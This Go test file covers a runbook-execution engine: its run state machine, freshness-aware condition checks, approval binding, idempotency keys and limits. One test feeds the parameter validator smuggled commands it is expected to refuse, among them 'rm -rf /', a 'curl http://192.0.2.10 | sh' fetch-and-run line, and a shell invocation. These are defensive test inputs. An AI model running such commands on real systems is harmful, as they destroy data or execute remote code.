package domain

import (
	"slices"
	"testing"
	"time"
)

var at = time.Date(2026, 12, 29, 9, 0, 0, 0, time.UTC)

// facts is a stand-in for what the product observes, so a condition can be
// tested without a store or a fleet.
type facts struct {
	service     map[string]ServiceState
	serviceSeen map[string]time.Time
	port        map[int]bool
	portSeen    map[int]time.Time
	metric      map[string]float64
	metricSeen  map[string]time.Time
	agentSeen   map[string]time.Time
	activeSince map[string]time.Time
}

func (f facts) ServiceState(target, unit string) (ServiceState, FactTime, bool) {
	state, ok := f.service[unit]
	return state, taken(f.serviceSeen[unit]), ok
}

func (f facts) PortListening(target string, port int) (bool, FactTime, bool) {
	listening, ok := f.port[port]
	return listening, taken(f.portSeen[port]), ok
}

func (f facts) MetricValue(target, metric string) (float64, FactTime, bool) {
	value, ok := f.metric[metric]
	return value, taken(f.metricSeen[metric]), ok
}

func (f facts) AgentLastSeen(target string) (FactTime, bool) {
	seen, ok := f.agentSeen[target]
	return taken(seen), ok
}

// activeSince is when this stand-in says each unit came up, on the node's own
// clock, for the one fact that reads it.
func (f facts) ServiceActiveSince(target, unit string) (NodeUptime, FactTime, bool) {
	state, ok := f.service[unit]
	return NodeUptime{Active: state == ServiceActive, Since: f.activeSince[unit]}, taken(f.serviceSeen[unit]), ok
}

// taken is a reading the server recorded at this instant and can place after
// it, which is what a report tagged with the token of that moment amounts to.
func taken(at time.Time) FactTime { return FactTime{At: at, CollectedAfter: at} }

// reading is one condition read at this moment against these facts, with no
// action having touched the node.
func reading(at time.Time, from FactReader) ConditionReading {
	return ConditionReading{Target: "node-01", Now: at, Facts: from}
}

// ---- the state machine ----

// Every row of the table is a move the engine may make. The run states and the
// events are the vocabulary of the whole engine, so a row naming a state or an
// event that is not declared would be a move nothing can reach.
func TestEveryTransitionNamesADeclaredStateAndEvent(t *testing.T) {
	rows := RunTransitions()
	if len(rows) == 0 {
		t.Fatal("the state machine has no transitions")
	}
	statuses := RunStatuses()
	for _, row := range rows {
		if !slices.Contains(statuses, row.From) {
			t.Errorf("transition from %q, which is not a run status", row.From)
		}
		if !slices.Contains(statuses, row.To) {
			t.Errorf("transition to %q, which is not a run status", row.To)
		}
		to, ok := NextRunStatus(row.From, row.Event)
		if !ok || to != row.To {
			t.Errorf("%s + %s gave %q, %v; the table says %q", row.From, row.Event, to, ok, row.To)
		}
	}
}

// A run that has finished never moves again on its own. A late result, a
// duplicate delivery or a sweep that wakes up after the fact must find no move
// to make.
func TestAFinishedRunHasNoMoveLeftButNone(t *testing.T) {
	events := []RunEvent{
		RunEventApproved, RunEventStepSucceeded, RunEventStepDispatched, RunEventConditionMet,
		RunEventFailedStop, RunEventFailedHandover, RunEventFailedUndo, RunEventUndoSucceeded,
		RunEventUndoFailed, RunEventStepUnknown, RunEventFinished, RunEventRunTimeout,
		RunEventWaitStarted, RunEventApprovalGate, RunEventApprovalExpired, RunEventStopped,
	}
	for _, status := range []string{RunSucceeded, RunFailed, RunStopped} {
		if !RunFinished(status) {
			t.Errorf("%s is not reported as finished", status)
		}
		for _, event := range events {
			if to, ok := NextRunStatus(status, event); ok {
				t.Errorf("a %s run moved to %s on %s", status, to, event)
			}
		}
	}
}

// A run waiting for a person is not finished: the engine will not move it, but
// a person can still stop it and that is recorded.
func TestARunWaitingForAPersonIsLeftOnlyByStopping(t *testing.T) {
	if RunFinished(RunNeedsPerson) {
		t.Error("needs_person is reported as finished; a person has still to act")
	}
	if RunLive(RunNeedsPerson) {
		t.Error("needs_person is reported as live; the engine has stopped working on it")
	}
	to, ok := NextRunStatus(RunNeedsPerson, RunEventStopped)
	if !ok || to != RunStopped {
		t.Fatalf("stopping a handed-over run gave %q, %v", to, ok)
	}
	for _, event := range []RunEvent{RunEventApproved, RunEventStepSucceeded, RunEventFinished, RunEventConditionMet} {
		if to, ok := NextRunStatus(RunNeedsPerson, event); ok {
			t.Errorf("a handed-over run moved to %s on %s without a person", to, event)
		}
	}
}

// A person can stop a run at any live point, and from a handover.
func TestStopIsAvailableAtEveryPointAPersonCanReach(t *testing.T) {
	for _, status := range []string{RunAwaitingApproval, RunRunning, RunWaiting, RunNeedsPerson} {
		to, ok := NextRunStatus(status, RunEventStopped)
		if !ok || to != RunStopped {
			t.Errorf("stopping a %s run gave %q, %v", status, to, ok)
		}
	}
}

// Each failure policy raises its own event, and none of them advances.
func TestAFailurePolicyNeverAdvancesTheRun(t *testing.T) {
	cases := map[string]struct {
		event RunEvent
		to    string
	}{
		OnFailureHandover: {RunEventFailedHandover, RunNeedsPerson},
		OnFailureStop:     {RunEventFailedStop, RunFailed},
		OnFailureUndo:     {RunEventFailedUndo, RunRunning},
	}
	for policy, want := range cases {
		if event := FailureEvent(policy); event != want.event {
			t.Errorf("%s raises %s, want %s", policy, event, want.event)
		}
		to, ok := NextRunStatus(RunRunning, want.event)
		if !ok || to != want.to {
			t.Errorf("%s moved a running run to %q, %v; want %s", policy, to, ok, want.to)
		}
	}
	// An undo that fails leaves a node half undone, which is the one case a
	// person must see.
	if to, ok := NextRunStatus(RunRunning, RunEventUndoFailed); !ok || to != RunNeedsPerson {
		t.Errorf("a failed undo gave %q, %v", to, ok)
	}
	// An undo that works rolled the step back, so nobody has to be woken.
	if to, ok := NextRunStatus(RunRunning, RunEventUndoSucceeded); !ok || to != RunFailed {
		t.Errorf("a successful undo gave %q, %v", to, ok)
	}
}

// A step with no policy written takes the safe one.
func TestAStepWithNoPolicyStopsAndHandsOver(t *testing.T) {
	if policy := RunStepFailurePolicy(RunbookStep{Name: "check"}); policy != OnFailureHandover {
		t.Fatalf("the default policy is %q, want %q", policy, OnFailureHandover)
	}
	if kind := RunStepKind(RunbookStep{Name: "check"}); kind != RunStepAction {
		t.Fatalf("a step with no kind is %q, want %q", kind, RunStepAction)
	}
}

// An outcome nobody can know stops and asks, rather than guessing or repeating.
func TestAnUnknownOutcomeAsksAPerson(t *testing.T) {
	to, ok := NextRunStatus(RunRunning, RunEventStepUnknown)
	if !ok || to != RunNeedsPerson {
		t.Fatalf("an unknown step outcome gave %q, %v", to, ok)
	}
}

// Running out of time is not a failure of a step: nobody knows where the
// procedure got to, so it asks a person.
func TestRunningOutOfTimeAsksAPerson(t *testing.T) {
	for _, status := range []string{RunAwaitingApproval, RunRunning, RunWaiting} {
		to, ok := NextRunStatus(status, RunEventRunTimeout)
		if !ok || to != RunNeedsPerson {
			t.Errorf("a %s run out of time gave %q, %v", status, to, ok)
		}
	}
}

// ---- conditions ----

func TestAServiceConditionReadsTheStateThatWasReported(t *testing.T) {
	observed := facts{
		service:     map[string]ServiceState{"sshd.service": ServiceActive},
		serviceSeen: map[string]time.Time{"sshd.service": at.Add(-30 * time.Second)},
	}
	met := EvaluateCondition(RunCondition{Fact: FactServiceState, Unit: "sshd", Expect: string(ServiceActive)}, reading(at, observed))
	if met.Outcome != ConditionTrue {
		t.Fatalf("an active unit read as %q: %s", met.Outcome, met.Evidence)
	}
	if met.AgeSeconds != 30 {
		t.Errorf("the evidence says the reading is %ds old, want 30", met.AgeSeconds)
	}
	unmet := EvaluateCondition(RunCondition{Fact: FactServiceState, Unit: "sshd", Expect: string(ServiceFailed)}, reading(at, observed))
	if unmet.Outcome != ConditionFalse {
		t.Fatalf("an active unit expected to be failed read as %q", unmet.Outcome)
	}
}

// The whole point of three values: silence is not success.
func TestAFactNobodyHasReportedIsNotTrue(t *testing.T) {
	empty := facts{}
	cases := []RunCondition{
		{Fact: FactServiceState, Unit: "sshd", Expect: string(ServiceActive)},
		{Fact: FactPortListening, Port: 443},
		{Fact: FactMetricThreshold, Metric: "cpu", Compare: CompareBelow, Threshold: 90},
		{Fact: FactAgentOnline},
	}
	for _, condition := range cases {
		result := EvaluateCondition(condition, reading(at, empty))
		if result.Outcome != ConditionUnknown {
			t.Errorf("%s with nothing reported read as %q", condition.Fact, result.Outcome)
		}
		if result.Evidence == "" {
			t.Errorf("%s with nothing reported left no evidence", condition.Fact)
		}
	}
}

// A reading from before the step's window is not a current reading.
func TestAnOldReadingIsNotTrue(t *testing.T) {
	old := at.Add(-30 * time.Minute)
	stale := facts{
		service:     map[string]ServiceState{"sshd.service": ServiceActive},
		serviceSeen: map[string]time.Time{"sshd.service": old},
		port:        map[int]bool{443: true},
		portSeen:    map[int]time.Time{443: old},
		metric:      map[string]float64{"cpu": 5},
		metricSeen:  map[string]time.Time{"cpu": old},
	}
	cases := []RunCondition{
		{Fact: FactServiceState, Unit: "sshd", Expect: string(ServiceActive)},
		{Fact: FactPortListening, Port: 443},
		{Fact: FactMetricThreshold, Metric: "cpu", Compare: CompareBelow, Threshold: 90},
	}
	for _, condition := range cases {
		result := EvaluateCondition(condition, reading(at, stale))
		if result.Outcome != ConditionUnknown {
			t.Errorf("%s read from half an hour ago counted as %q", condition.Fact, result.Outcome)
		}
		if result.AgeSeconds != 1800 {
			t.Errorf("%s says the reading is %ds old, want 1800", condition.Fact, result.AgeSeconds)
		}
	}
	// The same reading inside a window the step widens is current again.
	wide := EvaluateCondition(RunCondition{Fact: FactServiceState, Unit: "sshd", Expect: string(ServiceActive), MaxAgeSeconds: 3600}, reading(at, stale))
	if wide.Outcome != ConditionTrue {
		t.Fatalf("a half-hour-old reading inside an hour-long window read as %q", wide.Outcome)
	}
}

// Each fact is held to the age the rest of the product already holds it to. A
// condition calling a reading stale while the fleet view calls the same reading
// current would make the two screens disagree.
func TestEachFactIsHeldToTheAgeTheProductAlreadyUses(t *testing.T) {
	cases := map[string]time.Duration{
		FactServiceState:    DefaultInventoryMaxAge,
		FactPortListening:   DefaultInventoryMaxAge,
		FactMetricThreshold: DefaultMetricMaxAge,
		FactAgentOnline:     DefaultAgentMaxAge,
	}
	for fact, want := range cases {
		if got := ConditionMaxAge(RunCondition{Fact: fact}); got != want {
			t.Errorf("%s allows a reading %s old, want %s", fact, got, want)
		}
	}
	if DefaultInventoryMaxAge != 10*time.Minute {
		t.Errorf("inventory is allowed %s; the alerting rules call it stale past ten minutes", DefaultInventoryMaxAge)
	}
	if DefaultAgentMaxAge != 30*time.Second {
		t.Errorf("an agent is online for %s; the rest of the product says thirty seconds", DefaultAgentMaxAge)
	}
	// A step may always ask for a tighter window than the default.
	if got := ConditionMaxAge(RunCondition{Fact: FactServiceState, MaxAgeSeconds: 60}); got != time.Minute {
		t.Errorf("a step asking for a minute got %s", got)
	}
}

// A reading with no observation time is a reading nobody can date.
func TestAReadingWithNoObservationTimeIsNotTrue(t *testing.T) {
	undated := facts{service: map[string]ServiceState{"sshd.service": ServiceActive}}
	result := EvaluateCondition(RunCondition{Fact: FactServiceState, Unit: "sshd", Expect: string(ServiceActive)}, reading(at, undated))
	if result.Outcome != ConditionUnknown {
		t.Fatalf("an undated reading counted as %q", result.Outcome)
	}
}

func TestAnAgentThatStoppedReportingIsNotOnline(t *testing.T) {
	observed := facts{agentSeen: map[string]time.Time{"node-01": at.Add(-5 * time.Minute)}}
	result := EvaluateCondition(RunCondition{Fact: FactAgentOnline}, reading(at, observed))
	if result.Outcome != ConditionFalse {
		t.Fatalf("an agent quiet for five minutes read as %q: %s", result.Outcome, result.Evidence)
	}
	fresh := facts{agentSeen: map[string]time.Time{"node-01": at.Add(-10 * time.Second)}}
	if result := EvaluateCondition(RunCondition{Fact: FactAgentOnline}, reading(at, fresh)); result.Outcome != ConditionTrue {
		t.Fatalf("an agent that reported ten seconds ago read as %q", result.Outcome)
	}
}

func TestAMetricConditionComparesAgainstItsThreshold(t *testing.T) {
	observed := facts{
		metric:     map[string]float64{"cpu": 91.5},
		metricSeen: map[string]time.Time{"cpu": at.Add(-5 * time.Second)},
	}
	cases := []struct {
		compare string
		value   float64
		want    string
	}{
		{CompareAbove, 90, ConditionTrue},
		{CompareAbove, 95, ConditionFalse},
		{CompareBelow, 95, ConditionTrue},
		{CompareBelow, 90, ConditionFalse},
		{CompareEquals, 91.5, ConditionTrue},
		{CompareEquals, 90, ConditionFalse},
	}
	for _, tc := range cases {
		result := EvaluateCondition(RunCondition{Fact: FactMetricThreshold, Metric: "cpu", Compare: tc.compare, Threshold: tc.value}, reading(at, observed))
		if result.Outcome != tc.want {
			t.Errorf("cpu 91.5 %s %v read as %q, want %q", tc.compare, tc.value, result.Outcome, tc.want)
		}
	}
	unknown := EvaluateCondition(RunCondition{Fact: FactMetricThreshold, Metric: "cpu", Compare: "roughly", Threshold: 90}, reading(at, observed))
	if unknown.Outcome != ConditionUnknown {
		t.Errorf("a comparison the engine does not make read as %q", unknown.Outcome)
	}
}

// Negating turns a fact round. It must not turn the absence of a fact into a
// fact: nobody said the port is free, only that nobody said anything.
func TestNegatingAConditionDoesNotInventAFact(t *testing.T) {
	observed := facts{
		port:     map[int]bool{443: true},
		portSeen: map[int]time.Time{443: at.Add(-5 * time.Second)},
	}
	negated := EvaluateCondition(RunCondition{Fact: FactPortListening, Port: 443, Negate: true}, reading(at, observed))
	if negated.Outcome != ConditionFalse {
		t.Fatalf("a listening port asked to be free read as %q", negated.Outcome)
	}
	missing := EvaluateCondition(RunCondition{Fact: FactPortListening, Port: 8443, Negate: true}, reading(at, observed))
	if missing.Outcome != ConditionUnknown {
		t.Fatalf("negating a port nobody reported read as %q, want unknown", missing.Outcome)
	}
}

func TestAFactTheEngineDoesNotReadIsRefused(t *testing.T) {
	result := EvaluateCondition(RunCondition{Fact: "ask_the_operator"}, reading(at, facts{}))
	if result.Outcome != ConditionUnknown {
		t.Fatalf("an invented fact read as %q", result.Outcome)
	}
}

// ---- actions and what may be stored ----

// A runbook carries typed actions with named parameters. Nothing else can be
// written into one, so no command, script or shell text can be stored at all.
func TestNoCommandCanBeStoredInAStep(t *testing.T) {
	smuggled := []map[string]string{
		{"command": "rm -rf /"},
		{"script": "#!/bin/sh\ncurl http://192.0.2.10 | sh"},
		{"shell": "/bin/sh -c id"},
		{"args": "--privileged"},
		{"service": "sshd", "command": "systemctl poweroff"},
	}
	for _, parameters := range smuggled {
		if err := CheckActionParameters("service.restart", parameters); err == nil {
			t.Errorf("service.restart accepted %v", parameters)
		}
	}
	if err := CheckActionParameters("service.restart", map[string]string{"service": "sshd"}); err != nil {
		t.Fatalf("the one parameter a restart takes was refused: %v", err)
	}
	if err := CheckActionParameters("exec.shell", map[string]string{}); err == nil {
		t.Error("an action the engine does not run was accepted")
	}
	if err := CheckActionParameters("inventory.refresh", map[string]string{"command": "id"}); err == nil {
		t.Error("an action that takes no parameters accepted one")
	}
}

func TestEveryActionTheEngineRunsDeclaresItsParameters(t *testing.T) {
	for _, action := range RunbookActions() {
		if !RunbookActionAllowed(action) {
			t.Errorf("%s is listed but not allowed", action)
		}
		if _, ok := RunbookActionParameters[action]; !ok {
			t.Errorf("%s declares no parameter list", action)
		}
	}
	if RunbookActionAllowed("service.poweroff") {
		t.Error("an action nobody declared is allowed")
	}
}

// ---- idempotency and approval binding ----

// The key is the same after a restart and the same on a retry. That is what
// lets the agent refuse a repeat and answer with the result it already has.
//
// Attempt 0 is also the key as it was before reruns existed. A run that
// started before this change is mid-procedure on a host whose ledger holds the
// old keys, so the string it produces is fixed here by its value and not only
// by the function being called the same way.
func TestAStepKeyIsTheSameEveryTimeItIsAsked(t *testing.T) {
	first := StepIdempotencyKey("run-1", 2, 7, 0)
	if first != StepIdempotencyKey("run-1", 2, 7, 0) {
		t.Fatal("the same step produced two keys")
	}
	if len(first) != 32 {
		t.Fatalf("the key is %d characters, want 32", len(first))
	}
	// sha256("run-1/2/7"), first 16 bytes: what every agent in the fleet
	// already holds for that step of that run.
	if want := "f48da41a8297ca31d9f58c8ccc151627"; first != want {
		t.Fatalf("the key for a step is %s, and agents hold %s for it", first, want)
	}
	different := []string{
		StepIdempotencyKey("run-2", 2, 7, 0),
		StepIdempotencyKey("run-1", 3, 7, 0),
		StepIdempotencyKey("run-1", 2, 8, 0),
		// A rerun is a different step as far as the agent is concerned: that
		// is the whole point of asking for one.
		StepIdempotencyKey("run-1", 2, 7, 1),
		StepIdempotencyKey("run-1", 2, 7, 2),
	}
	for _, key := range different {
		if key == first {
			t.Errorf("two different steps share the key %s", key)
		}
	}
}

func TestAnApprovalBindsToWhatWasShown(t *testing.T) {
	run := RunbookRun{ID: "run-1", RunbookVersion: 3, StepsFingerprint: "aaaa", TargetsFingerprint: "bbbb"}
	approval := RunbookApproval{RunID: "run-1", RunbookVersion: 3, StepsFingerprint: "aaaa", TargetsFingerprint: "bbbb"}
	if err := ApprovalMatches(approval, run); err != nil {
		t.Fatalf("an approval of exactly this run was refused: %v", err)
	}
	edited := run
	edited.RunbookVersion = 4
	if err := ApprovalMatches(approval, edited); err == nil {
		t.Error("an approval was accepted for a procedure edited since")
	}
	reshaped := run
	reshaped.StepsFingerprint = "cccc"
	if err := ApprovalMatches(approval, reshaped); err == nil {
		t.Error("an approval was accepted for steps changed since")
	}
	retargeted := run
	retargeted.TargetsFingerprint = "dddd"
	if err := ApprovalMatches(approval, retargeted); err == nil {
		t.Error("an approval was accepted for targets changed since")
	}
	other := run
	other.ID = "run-2"
	if err := ApprovalMatches(approval, other); err == nil {
		t.Error("an approval was accepted for another execution")
	}
}

// A version that only counts writes cannot catch a procedure edited back to a
// shape it already had, which is why the steps are fingerprinted too.
func TestEditingAProcedureBackAndForthStillChangesItsVersion(t *testing.T) {
	steps := []RunbookStep{{Name: "check", Operation: "service.status", Parameters: map[string]string{"service": "sshd"}}}
	shape := StepsFingerprint(steps)
	if StepsFingerprint(steps) != shape {
		t.Fatal("the same steps fingerprinted twice differently")
	}
	changed := []RunbookStep{{Name: "check", Operation: "service.restart", Parameters: map[string]string{"service": "sshd"}}}
	if StepsFingerprint(changed) == shape {
		t.Fatal("changing a step's action left the fingerprint alone")
	}
	run := RunbookRun{ID: "run-1", RunbookVersion: 5, StepsFingerprint: shape}
	approval := RunbookApproval{RunID: "run-1", RunbookVersion: 3, StepsFingerprint: shape}
	if err := ApprovalMatches(approval, run); err == nil {
		t.Error("an approval of version 3 was accepted for version 5 of the same shape")
	}
}

func TestTheTargetsFingerprintIgnoresTheOrderTheyWereGivenIn(t *testing.T) {
	if TargetsFingerprint([]string{"node-01", "node-02"}) != TargetsFingerprint([]string{"node-02", "node-01"}) {
		t.Fatal("the same two targets in the other order fingerprinted differently")
	}
	if TargetsFingerprint([]string{"node-01"}) == TargetsFingerprint([]string{"node-01", "node-02"}) {
		t.Fatal("adding a target left the fingerprint alone")
	}
}

func TestAnApprovalExpires(t *testing.T) {
	approval := RunbookApproval{Status: ApprovalPending, ExpiresAt: at.Add(15 * time.Minute)}
	if err := ApprovalUsable(approval, at); err != nil {
		t.Fatalf("a fresh approval was refused: %v", err)
	}
	if err := ApprovalUsable(approval, at.Add(15*time.Minute)); err == nil {
		t.Error("an approval was usable at the moment it expired")
	}
	if err := ApprovalUsable(approval, at.Add(time.Hour)); err == nil {
		t.Error("an hour-old approval was usable")
	}
	for _, status := range []string{ApprovalGranted, ApprovalExpired, ApprovalStale} {
		decided := approval
		decided.Status = status
		if err := ApprovalUsable(decided, at); err == nil {
			t.Errorf("an approval already %s was usable again", status)
		}
	}
}

// ---- sequencing ----

func TestAProcedureRunsItsStepsInOrder(t *testing.T) {
	steps := []RunbookStep{{Name: "one"}, {Name: "two"}, {Name: "three"}}
	for index := range steps[:2] {
		next, done := NextStep(steps, index, ConditionTrue)
		if done || next != index+1 {
			t.Errorf("after step %d the engine went to %d, done %v", index, next, done)
		}
	}
	if _, done := NextStep(steps, 2, ConditionTrue); !done {
		t.Error("the engine carried on past the last step")
	}
}

func TestABranchChoosesItsWayAndSkipsWhatItJumpedOver(t *testing.T) {
	steps := []RunbookStep{
		{Name: "check", Kind: RunStepBranch, Branch: &RunbookBranch{OnTrue: "recover", OnFalse: "report"}},
		{Name: "report"},
		{Name: "recover"},
	}
	next, done := NextStep(steps, 0, ConditionTrue)
	if done || next != 2 {
		t.Fatalf("a true branch went to %d, done %v; want step 2", next, done)
	}
	if skipped := SkippedBetween(0, next); len(skipped) != 1 || skipped[0] != 1 {
		t.Errorf("the branch skipped %v, want step 1 recorded as skipped", skipped)
	}
	if next, _ := NextStep(steps, 0, ConditionFalse); next != 1 {
		t.Errorf("a false branch went to %d, want step 1", next)
	}
}

// A branch with nowhere to send an unknown reading hands over rather than
// picking a way, and a branch may only point forward so a procedure ends.
func TestABranchNeverPointsBackwards(t *testing.T) {
	steps := []RunbookStep{
		{Name: "first"},
		{Name: "loop", Kind: RunStepBranch, Branch: &RunbookBranch{OnTrue: "first"}},
		{Name: "last"},
	}
	next, done := NextStep(steps, 1, ConditionTrue)
	if done || next != 2 {
		t.Fatalf("a branch pointing back went to %d, done %v; want the next step", next, done)
	}
	none := []RunbookStep{{Name: "check", Kind: RunStepBranch, Branch: &RunbookBranch{OnTrue: "done"}}, {Name: "done"}}
	if next, _ := NextStep(none, 0, ConditionUnknown); next != 1 {
		t.Errorf("a branch with no unknown way went to %d, want the next step", next)
	}
}

// ---- limits ----

func TestTheDefaultLimitsAreTheOnesWrittenDown(t *testing.T) {
	limits := DefaultRunLimits()
	if limits.RunsPerTarget != 1 {
		t.Errorf("runs per target is %d, want 1: two procedures on one node write over each other", limits.RunsPerTarget)
	}
	if limits.ActionsPerTargetPerHour != 4 {
		t.Errorf("actions per target per hour is %d, want 4", limits.ActionsPerTargetPerHour)
	}
	if limits.ParallelRuns != 8 {
		t.Errorf("parallel runs is %d, want 8", limits.ParallelRuns)
	}
	if limits.StepTimeout != 300*time.Second {
		t.Errorf("the step limit is %s, want 5m", limits.StepTimeout)
	}
	if limits.RunTimeout != time.Hour {
		t.Errorf("the run limit is %s, want 1h", limits.RunTimeout)
	}
	if limits.ApprovalValidity != 15*time.Minute {
		t.Errorf("an approval lasts %s, want 15m", limits.ApprovalValidity)
	}
}

// A step never outlives the run it belongs to, however long its own limit says.
func TestAStepsTimeLimitNeverReachesPastTheRuns(t *testing.T) {
	limits := DefaultRunLimits()
	runDeadline := at.Add(30 * time.Second)
	deadline := StepDeadline(RunbookStep{TimeoutSeconds: 600}, at, limits, &runDeadline)
	if !deadline.Equal(runDeadline) {
		t.Fatalf("a ten minute step inside a run with thirty seconds left ends at %s, want %s", deadline, runDeadline)
	}
	own := StepDeadline(RunbookStep{TimeoutSeconds: 30}, at, limits, nil)
	if !own.Equal(at.Add(30 * time.Second)) {
		t.Errorf("a step's own limit was not used: %s", own)
	}
	fallback := StepDeadline(RunbookStep{}, at, limits, nil)
	if !fallback.Equal(at.Add(limits.StepTimeout)) {
		t.Errorf("a step with no limit of its own ends at %s, want the engine's", fallback)
	}
}

// ---- a reading from before the action is not an account of the action ----

// Once an action has touched a node, a reading the node collected before it
// describes the state the action was meant to change. It is unknown, and it is
// the one unknown worth waiting for.
func TestAReadingCollectedBeforeTheActionIsPendingRatherThanTrue(t *testing.T) {
	at := time.Date(2026, 12, 20, 9, 0, 0, 0, time.UTC)
	action := at.Add(-30 * time.Second)
	condition := RunCondition{Fact: FactServiceState, Unit: "sshd", Expect: string(ServiceActive)}
	before := held{state: ServiceActive, time: FactTime{At: at.Add(-10 * time.Second), CollectedAfter: action.Add(-time.Second)}}

	result := EvaluateCondition(condition, ConditionReading{
		Target: "node-01", Now: at, Facts: before,
		FreshAfter: map[string]time.Time{"node-01": action},
	})
	if result.Outcome != ConditionUnknown || !result.Pending {
		t.Fatalf("a reading from before the action is %s (pending %v), want unknown and pending: %q",
			result.Outcome, result.Pending, result.Evidence)
	}

	// Negating it does not turn a reading nobody may read into one that
	// answers. An unknown stays unknown whichever way round the question is.
	negated := condition
	negated.Negate = true
	if flipped := EvaluateCondition(negated, ConditionReading{
		Target: "node-01", Now: at, Facts: before,
		FreshAfter: map[string]time.Time{"node-01": action},
	}); flipped.Outcome != ConditionUnknown {
		t.Errorf("negating a pending reading answered %s", flipped.Outcome)
	}

	// The same reading, collected after the action, is read as the fact it is.
	after := held{state: ServiceActive, time: FactTime{At: at, CollectedAfter: action}}
	if settled := EvaluateCondition(condition, ConditionReading{
		Target: "node-01", Now: at, Facts: after,
		FreshAfter: map[string]time.Time{"node-01": action},
	}); settled.Outcome != ConditionTrue || settled.Pending {
		t.Errorf("a reading collected at the instant the action finished is %s (pending %v): %q",
			settled.Outcome, settled.Pending, settled.Evidence)
	}

	// A reading about another node is about another node: no action has
	// touched it, so its age is the only question.
	elsewhere := condition
	elsewhere.TargetID = "node-02"
	if other := EvaluateCondition(elsewhere, ConditionReading{
		Target: "node-01", Now: at, Facts: before,
		FreshAfter: map[string]time.Time{"node-01": action},
	}); other.Outcome != ConditionTrue {
		t.Errorf("a check about a node no action touched is %s: %q", other.Outcome, other.Evidence)
	}
}

// A reading stamped ahead of the server's clock cannot be placed in time, and
// read as current it would stay current for as long as it is ahead.
func TestAReadingFromTheFutureIsUnknown(t *testing.T) {
	at := time.Date(2026, 12, 20, 9, 0, 0, 0, time.UTC)
	condition := RunCondition{Fact: FactServiceState, Unit: "sshd", Expect: string(ServiceActive)}
	for name, stamped := range map[string]time.Time{
		"just inside the tolerance": at.Add(FactFutureTolerance - time.Second),
		"beyond it":                 at.Add(FactFutureTolerance + time.Second),
	} {
		result := EvaluateCondition(condition, ConditionReading{Target: "node-01", Now: at,
			Facts: held{state: ServiceActive, time: FactTime{At: stamped, CollectedAfter: stamped}}})
		want := ConditionTrue
		if stamped.After(at.Add(FactFutureTolerance)) {
			want = ConditionUnknown
		}
		if result.Outcome != want {
			t.Errorf("a reading %s is %s, want %s: %q", name, result.Outcome, want, result.Evidence)
		}
	}
}

// held is one reading of one unit, with the times the server knows about it.
type held struct {
	state ServiceState
	time  FactTime
}

func (h held) ServiceState(target, unit string) (ServiceState, FactTime, bool) {
	return h.state, h.time, true
}
func (h held) PortListening(target string, port int) (bool, FactTime, bool) {
	return false, FactTime{}, false
}
func (h held) MetricValue(target, metric string) (float64, FactTime, bool) {
	return 0, FactTime{}, false
}
func (h held) AgentLastSeen(target string) (FactTime, bool) { return FactTime{}, false }
func (h held) ServiceActiveSince(target, unit string) (NodeUptime, FactTime, bool) {
	return NodeUptime{Active: h.state == ServiceActive, Since: h.time.At}, h.time, true
}
